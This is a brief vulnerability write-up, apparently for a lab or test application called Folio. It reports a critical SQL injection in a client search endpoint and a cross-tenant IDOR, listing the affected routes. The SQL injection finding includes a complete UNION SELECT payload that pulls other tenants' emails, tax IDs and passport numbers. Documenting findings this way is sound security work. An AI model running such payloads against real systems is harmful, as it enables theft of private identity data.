# Folio Write-up

### SQL Injection

**Severity:** Critical

**Endpoint:** `clients/services.py`, `clients/views.py` (`GET /api/clients/search/?q=...`)

**Payload:** 

    %' ) UNION SELECT id, name, email, phone, tax_id, passport_no FROM clients_clientrecord WHERE tenant_id <> '59748f5b-6b26-5731-a169-715b7a67569b' --

<img width="1488" height="835" alt="image" src="https://github.com/user-attachments/assets/db2fd4ce-9542-443f-b61c-328a9c552789" />

### Cross-tenant IDOR

**Severity:** Critical

**Endpoint:** `clients/views.py`, `documents/views.py` (`GET/PATCH/DELETE /api/clients/<id>/`, `GET /api/documents/<id>/`, `GET /api/documents/<id>/download/`, `/clients/<id>/`, `/documents/<id>/download/`)

